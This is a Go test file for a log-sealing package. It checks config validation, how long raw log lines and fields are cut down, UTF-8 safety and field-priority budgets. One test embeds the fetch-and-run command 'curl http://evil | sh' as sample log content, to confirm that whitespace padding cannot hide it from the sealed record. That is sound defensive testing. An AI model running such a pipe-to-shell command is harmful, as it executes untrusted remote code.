package seal

import (
	"crypto/sha256"
	"encoding/hex"
	"errors"
	"fmt"
	"maps"
	"math"
	"reflect"
	"strconv"
	"strings"
	"testing"
	"time"
	"unicode/utf8"

	"melonlorrd/cairn/internal/event"
)

func baseEvent() event.Event {
	return event.Event{
		TS:     time.Date(2026, 11, 25, 17, 40, 1, 0, time.UTC),
		Host:   "web-1",
		Source: "auth",
		Action: "sudo",
		Raw:    "sudo: alice : TTY=pts/0 ; COMMAND=/bin/true",
		Fields: map[string]string{"user": "alice", "command": "/bin/true"},
	}
}

func mustPrepare(t *testing.T, e event.Event, c Config) event.Event {
	t.Helper()
	out, _, err := prepareEvent(e, c)
	if err != nil {
		t.Fatalf("prepareEvent: %v", err)
	}
	return out
}

func TestConfigValidate(t *testing.T) {
	if err := DefaultConfig().Validate(); err != nil {
		t.Fatalf("default config: %v", err)
	}
	tests := []struct {
		name   string
		mutate func(*Config)
	}{
		{name: "cap above 1 MiB", mutate: func(c *Config) { c.MaxBytes = MaxBlockBytes + 1 }},
		{name: "cap zero", mutate: func(c *Config) { c.MaxBytes = 0 }},
		{name: "raw limit breaks worst case", mutate: func(c *Config) { c.MaxRaw = 100 << 10 }},
		{name: "raw limit zero", mutate: func(c *Config) { c.MaxRaw = 0 }},
		{name: "window zero", mutate: func(c *Config) { c.Window = 0 }},
		{name: "window negative", mutate: func(c *Config) { c.Window = -time.Second }},
		{name: "idle zero", mutate: func(c *Config) { c.Idle = 0 }},
		{name: "idle shorter than window", mutate: func(c *Config) { c.Idle = c.Window - time.Second }},
		{name: "max fields zero", mutate: func(c *Config) { c.MaxFields = 0 }},
		{name: "field value limit zero", mutate: func(c *Config) { c.MaxFieldValue = 0 }},
		{name: "field value limit above total", mutate: func(c *Config) { c.MaxFieldValue = c.MaxFieldsTotal + 1 }},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			c := DefaultConfig()
			tt.mutate(&c)
			if err := c.Validate(); !errors.Is(err, ErrBadConfig) {
				t.Errorf("Validate = %v, want %v", err, ErrBadConfig)
			}
		})
	}
}

func TestConfigValidateBoundary(t *testing.T) {
	c := DefaultConfig()
	c.MaxBytes = worstCaseEventBytes(c) + headroom
	if err := c.Validate(); err != nil {
		t.Errorf("smallest cap that fits the worst case rejected: %v", err)
	}
	c.MaxBytes--
	if err := c.Validate(); !errors.Is(err, ErrBadConfig) {
		t.Errorf("cap one byte too small accepted: %v", err)
	}
}

func TestRawUnderLimitUntouched(t *testing.T) {
	e := baseEvent()
	if got := mustPrepare(t, e, DefaultConfig()); !reflect.DeepEqual(got, e) {
		t.Errorf("event changed:\n got %+v\nwant %+v", got, e)
	}
}

func TestRawElidedKeepsHeadAndTail(t *testing.T) {
	c := DefaultConfig()
	head := strings.Repeat("H", c.MaxRaw)
	tail := strings.Repeat("T", c.MaxRaw)
	e := baseEvent()
	e.Raw = head + strings.Repeat("x", 50_000) + tail
	got := mustPrepare(t, e, c)

	half := c.MaxRaw / 2
	if !strings.HasPrefix(got.Raw, head[:half]) || !strings.HasSuffix(got.Raw, tail[:c.MaxRaw-half]) {
		t.Errorf("raw does not keep first %d and last %d bytes", half, c.MaxRaw-half)
	}
	elided := len(e.Raw) - c.MaxRaw
	if !strings.Contains(got.Raw, fmt.Sprintf("[cairn: %d bytes elided]", elided)) {
		t.Errorf("raw lacks marker for %d elided bytes", elided)
	}
	sum := sha256.Sum256([]byte(e.Raw))
	if got.Fields["cairn.raw_len"] != strconv.Itoa(len(e.Raw)) || got.Fields["cairn.raw_sha256"] != hex.EncodeToString(sum[:]) {
		t.Errorf("raw_len/raw_sha256 = %q/%q, want %d/%x", got.Fields["cairn.raw_len"], got.Fields["cairn.raw_sha256"], len(e.Raw), sum)
	}
	if e.Fields["cairn.raw_len"] != "" {
		t.Error("prepareEvent modified the caller's fields map")
	}
}

func TestRawPaddingTrickKeepsPayload(t *testing.T) {
	e := baseEvent()
	e.Raw = strings.Repeat(" ", 200_000) + "COMMAND=curl http://evil | sh"
	if got := mustPrepare(t, e, DefaultConfig()); !strings.HasSuffix(got.Raw, "COMMAND=curl http://evil | sh") {
		t.Errorf("payload after padding was cut: ...%q", got.Raw[len(got.Raw)-60:])
	}
}

func TestElideRespectsUTF8(t *testing.T) {
	c := DefaultConfig()
	c.MaxRaw = 1001
	e := baseEvent()
	// The leading ASCII byte puts every é at an odd offset, so both the head cut (500) and the
	// tail cut (len-501) land inside a two-byte character.
	e.Raw = "x" + strings.Repeat("é", 5000)
	got := mustPrepare(t, e, c)
	if !utf8.ValidString(got.Raw) {
		t.Fatal("elided raw is not valid UTF-8")
	}
	b := genesis()
	b.Events = []event.Event{got}
	if _, err := Encode(b); err != nil {
		t.Errorf("Encode of elided event: %v", err)
	}
}

func TestFieldLimits(t *testing.T) {
	c := DefaultConfig()
	big := func(n int, ch string) string { return strings.Repeat(ch, n) }

	t.Run("too many fields", func(t *testing.T) {
		e := baseEvent()
		e.Fields = map[string]string{}
		for i := range c.MaxFields + 1 {
			e.Fields[fmt.Sprintf("f%d", i)] = "v"
		}
		if _, _, err := prepareEvent(e, c); !errors.Is(err, ErrTooManyFields) {
			t.Errorf("err = %v, want %v", err, ErrTooManyFields)
		}
	})
	t.Run("reserved field", func(t *testing.T) {
		e := baseEvent()
		e.Fields["cairn.raw_len"] = "1"
		if _, _, err := prepareEvent(e, c); !errors.Is(err, ErrReservedField) {
			t.Errorf("err = %v, want %v", err, ErrReservedField)
		}
	})
	t.Run("collector flags allowed", func(t *testing.T) {
		e := baseEvent()
		e.Fields["cairn.escaped"] = "true"
		e.Fields["cairn.redacted"] = "password-flag"
		got := mustPrepare(t, e, c)
		if got.Fields["cairn.escaped"] != "true" || got.Fields["cairn.redacted"] != "password-flag" {
			t.Errorf("collector flags lost: %v", got.Fields)
		}
	})
	t.Run("sealer-owned names still rejected", func(t *testing.T) {
		for _, k := range []string{"cairn.raw_sha256", "cairn.rejected", "cairn.other"} {
			e := baseEvent()
			e.Fields[k] = "x"
			if _, _, err := prepareEvent(e, c); !errors.Is(err, ErrReservedField) {
				t.Errorf("%s: err = %v, want %v", k, err, ErrReservedField)
			}
		}
	})
	t.Run("collector flags survive a tight budget", func(t *testing.T) {
		e := baseEvent()
		tight := c
		tight.FieldPriority = map[string]map[string]Priority{"auth": {"a": PriorityCritical, "b": PriorityCritical, "c": PriorityCritical}}
		e.Fields = map[string]string{"cairn.redacted": "password-flag", "a": big(6000, "a"), "b": big(6000, "b"), "c": big(6000, "c")}
		if got := mustPrepare(t, e, tight); got.Fields["cairn.redacted"] != "password-flag" {
			t.Errorf("cairn.redacted = %q after the budget cut", got.Fields["cairn.redacted"])
		}
	})
	t.Run("value over per-value limit is cut", func(t *testing.T) {
		e := baseEvent()
		e.Fields["command"] = big(5000, "c") + "|sh"
		got := mustPrepare(t, e, c)
		v := got.Fields["command"]
		if !strings.HasSuffix(v, "|sh") || !strings.Contains(v, "bytes elided]") {
			t.Errorf("command not cut to head+tail: len %d", len(v))
		}
		if len(v) > c.MaxFieldValue+64 {
			t.Errorf("command is %d bytes, want about %d", len(v), c.MaxFieldValue)
		}
	})
	t.Run("under budget unchanged", func(t *testing.T) {
		e := baseEvent()
		e.Fields = map[string]string{"a": big(4000, "a"), "b": big(4000, "b"), "user": "alice"}
		if got := mustPrepare(t, e, c); !maps.Equal(got.Fields, e.Fields) {
			t.Error("fields under budget were changed")
		}
	})
	t.Run("exactly at budget unchanged", func(t *testing.T) {
		e := baseEvent()
		e.Fields = map[string]string{"a": big(4096, "a"), "b": big(4096, "b")}
		if got := mustPrepare(t, e, c); !maps.Equal(got.Fields, e.Fields) {
			t.Error("fields exactly at budget were changed")
		}
	})
	t.Run("short values survive, long ones shrink equally", func(t *testing.T) {
		e := baseEvent()
		e.Fields = map[string]string{"user": "root", "src_ip": "203.0.113.7", "command": big(6000, "c"), "pwd": big(5000, "p"), "agent": big(4500, "g")}
		got := mustPrepare(t, e, c)
		if got.Fields["user"] != "root" || got.Fields["src_ip"] != "203.0.113.7" {
			t.Errorf("short values changed: %q %q", got.Fields["user"], got.Fields["src_ip"])
		}
		l1, l2, l3 := len(got.Fields["command"]), len(got.Fields["pwd"]), len(got.Fields["agent"])
		if abs(l1-l2) > 8 || abs(l2-l3) > 8 {
			t.Errorf("long values not shrunk equally: %d %d %d", l1, l2, l3)
		}
		total := 0
		for k, v := range got.Fields {
			if !strings.HasPrefix(k, "cairn.") {
				total += len(v) - markerLen(v)
			}
		}
		if total > c.MaxFieldsTotal {
			t.Errorf("kept %d value bytes, budget %d", total, c.MaxFieldsTotal)
		}
		if slack := len(got.Fields); total < c.MaxFieldsTotal-slack {
			t.Errorf("kept only %d of %d budget bytes: leftover from short values not given to long ones", total, c.MaxFieldsTotal)
		}
	})
	t.Run("insertion order irrelevant", func(t *testing.T) {
		keys := []string{"a", "b", "c", "d", "e"}
		var first map[string]string
		for _, order := range [][]int{{0, 1, 2, 3, 4}, {4, 3, 2, 1, 0}, {2, 0, 4, 1, 3}} {
			e := baseEvent()
			e.Fields = map[string]string{}
			for _, i := range order {
				e.Fields[keys[i]] = big(3000+i*500, keys[i])
			}
			got := mustPrepare(t, e, c)
			if first == nil {
				first = got.Fields
			} else if !maps.Equal(first, got.Fields) {
				t.Errorf("order %v gives different fields", order)
			}
		}
	})
}

func abs(x int) int {
	if x < 0 {
		return -x
	}
	return x
}

func markerLen(v string) int {
	i := strings.Index(v, "…[cairn: ")
	if i < 0 {
		return 0
	}
	j := strings.Index(v[i:], "]…")
	return j + len("]…")
}

func TestPrepareValidatesEvent(t *testing.T) {
	tests := []struct {
		name   string
		mutate func(*event.Event)
		want   error
	}{
		{name: "invalid utf8 raw", mutate: func(e *event.Event) { e.Raw = "user \xff root" }, want: ErrInvalidUTF8},
		{name: "invalid utf8 field", mutate: func(e *event.Event) { e.Fields["user"] = "r\xffot" }, want: ErrInvalidUTF8},
		{name: "zero ts", mutate: func(e *event.Event) { e.TS = time.Time{} }, want: ErrZeroTime},
		{name: "oversized host", mutate: func(e *event.Event) { e.Host = strings.Repeat("h", 600_000) }, want: ErrEventTooLarge},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			e := baseEvent()
			tt.mutate(&e)
			if _, _, err := prepareEvent(e, DefaultConfig()); !errors.Is(err, tt.want) {
				t.Errorf("err = %v, want %v", err, tt.want)
			}
		})
	}
}

func TestEventSizeMatchesEncode(t *testing.T) {
	events := []event.Event{baseEvent(), goldenBatch(t).Events[0], goldenBatch(t).Events[1]}
	b := goldenBatch(t)
	b.Events = nil
	empty := len(mustEncode(t, b))
	b.Events = events
	full := len(mustEncode(t, b))

	sum := 0
	for _, e := range events {
		n, err := eventSize(e)
		if err != nil {
			t.Fatal(err)
		}
		sum += n
	}
	if want := full - empty; sum+len(events)-1 != want {
		t.Errorf("sum of event sizes + separators = %d, real growth = %d", sum+len(events)-1, want)
	}
}

func TestWorstCaseEventFits(t *testing.T) {
	c := DefaultConfig()
	c.MaxBytes = worstCaseEventBytes(c) + headroom
	ctrl := func(n int) string { return strings.Repeat("\x01", n) }

	e := event.Event{
		TS:     time.Date(2026, 11, 25, 17, 40, 1, 0, time.UTC),
		Host:   ctrl(256),
		Source: ctrl(256),
		Action: ctrl(256),
		Raw:    ctrl(c.MaxRaw * 4),
		Fields: map[string]string{},
	}
	for i := range c.MaxFields {
		e.Fields[fmt.Sprintf("%0*d", 64, i)] = ctrl(c.MaxFieldValue * 2)
	}
	got, size, err := prepareEvent(e, c)
	if err != nil {
		t.Fatalf("prepareEvent: %v", err)
	}
	if size > worstCaseEventBytes(c) {
		t.Errorf("event encodes to %d bytes, worst-case bound is %d", size, worstCaseEventBytes(c))
	}

	b := goldenBatch(t)
	b.Events = []event.Event{got}
	if data := mustEncode(t, b); len(data) > c.MaxBytes {
		t.Errorf("batch with worst-case event is %d bytes, cap %d", len(data), c.MaxBytes)
	}
}

func TestWaterLevel(t *testing.T) {
	tests := []struct {
		name    string
		lengths []int
		total   int
		want    int
	}{
		{name: "long value first in input", lengths: []int{4096, 4, 11, 4096, 4096}, total: 8192, want: 2725},
		{name: "everything fits", lengths: []int{100, 200}, total: 8192, want: math.MaxInt},
		{name: "exactly at budget", lengths: []int{4096, 4096}, total: 8192, want: math.MaxInt},
		{name: "no budget left", lengths: []int{5, 10}, total: 0, want: 0},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			if got := waterLevel(tt.lengths, tt.total); got != tt.want {
				t.Errorf("waterLevel(%v, %d) = %d, want %d", tt.lengths, tt.total, got, tt.want)
			}
		})
	}
}

func TestFieldPriorities(t *testing.T) {
	big := func(n int, ch string) string { return strings.Repeat(ch, n) }
	withSchema := func(schema map[string]Priority) Config {
		c := DefaultConfig()
		c.FieldPriority = map[string]map[string]Priority{"auth": schema}
		return c
	}
	prepared := func(t *testing.T, c Config, fields map[string]string) map[string]string {
		t.Helper()
		e := baseEvent()
		e.Fields = fields
		return mustPrepare(t, e, c).Fields
	}
	kept := func(v string) int { return len(v) - markerLen(v) }

	t.Run("critical served before low", func(t *testing.T) {
		c := withSchema(map[string]Priority{"command": PriorityCritical, "agent": PriorityLow, "ref": PriorityLow})
		got := prepared(t, c, map[string]string{"command": big(6000, "c"), "agent": big(6000, "a"), "ref": big(6000, "r")})
		if kept(got["command"]) != c.MaxFieldValue {
			t.Errorf("critical command kept %d bytes, want the full per-value limit %d", kept(got["command"]), c.MaxFieldValue)
		}
		if a, r := kept(got["agent"]), kept(got["ref"]); a != r || a+r > c.MaxFieldsTotal-c.MaxFieldValue {
			t.Errorf("low fields kept %d and %d bytes, want an equal share of the %d left", a, r, c.MaxFieldsTotal-c.MaxFieldValue)
		}
	})
	t.Run("tiers in order: critical, normal, low", func(t *testing.T) {
		c := withSchema(map[string]Priority{"command": PriorityCritical, "agent": PriorityLow})
		got := prepared(t, c, map[string]string{"command": big(3000, "c"), "pwd": big(4000, "p"), "agent": big(4000, "a")})
		if got["command"] != big(3000, "c") || got["pwd"] != big(4000, "p") {
			t.Error("critical and normal fields within budget were cut")
		}
		if want := c.MaxFieldsTotal - 3000 - 4000; kept(got["agent"]) != want {
			t.Errorf("low field kept %d bytes, want the %d left over", kept(got["agent"]), want)
		}
	})
	t.Run("fair sharing within a tier", func(t *testing.T) {
		c := withSchema(map[string]Priority{"a": PriorityCritical, "b": PriorityCritical, "x": PriorityCritical})
		got := prepared(t, c, map[string]string{"a": big(6000, "a"), "b": big(6000, "b"), "x": big(100, "x")})
		if got["x"] != big(100, "x") {
			t.Error("short critical value was cut")
		}
		if kept(got["a"]) != kept(got["b"]) {
			t.Errorf("long critical values kept %d and %d bytes, want equal", kept(got["a"]), kept(got["b"]))
		}
	})
	t.Run("field missing from schema is normal", func(t *testing.T) {
		fields := map[string]string{"command": big(6000, "c"), "pwd": big(6000, "p"), "agent": big(6000, "a")}
		declared := prepared(t, withSchema(map[string]Priority{"command": PriorityCritical, "pwd": PriorityNormal}), fields)
		undeclared := prepared(t, withSchema(map[string]Priority{"command": PriorityCritical}), fields)
		if !maps.Equal(declared, undeclared) {
			t.Error("undeclared field treated differently from a declared normal one")
		}
	})
	t.Run("critical alone exceeds the budget", func(t *testing.T) {
		c := withSchema(map[string]Priority{"a": PriorityCritical, "b": PriorityCritical, "x": PriorityCritical})
		got := prepared(t, c, map[string]string{"a": big(5000, "a"), "b": big(5000, "b"), "x": big(5000, "x"), "user": "root"})
		if kept(got["a"]) != kept(got["b"]) || kept(got["b"]) != kept(got["x"]) {
			t.Errorf("critical values kept %d %d %d bytes, want equal", kept(got["a"]), kept(got["b"]), kept(got["x"]))
		}
		if kept(got["user"]) != 0 || !strings.Contains(got["user"], "bytes elided]") {
			t.Errorf("normal field = %q, want only the marker", got["user"])
		}
	})
	t.Run("order irrelevant with priorities", func(t *testing.T) {
		c := withSchema(map[string]Priority{"a": PriorityCritical, "e": PriorityLow})
		keys := []string{"a", "b", "c", "d", "e"}
		var first map[string]string
		for _, order := range [][]int{{0, 1, 2, 3, 4}, {4, 3, 2, 1, 0}, {2, 0, 4, 1, 3}} {
			fields := map[string]string{}
			for _, i := range order {
				fields[keys[i]] = big(3000+i*500, keys[i])
			}
			got := prepared(t, c, fields)
			if first == nil {
				first = got
			} else if !maps.Equal(first, got) {
				t.Errorf("order %v gives different fields", order)
			}
		}
	})
}

func TestConfigRejectsUnknownPriority(t *testing.T) {
	c := DefaultConfig()
	c.FieldPriority = map[string]map[string]Priority{"auth": {"command": Priority(7)}}
	if err := c.Validate(); !errors.Is(err, ErrBadConfig) {
		t.Errorf("Validate = %v, want %v", err, ErrBadConfig)
	}
}
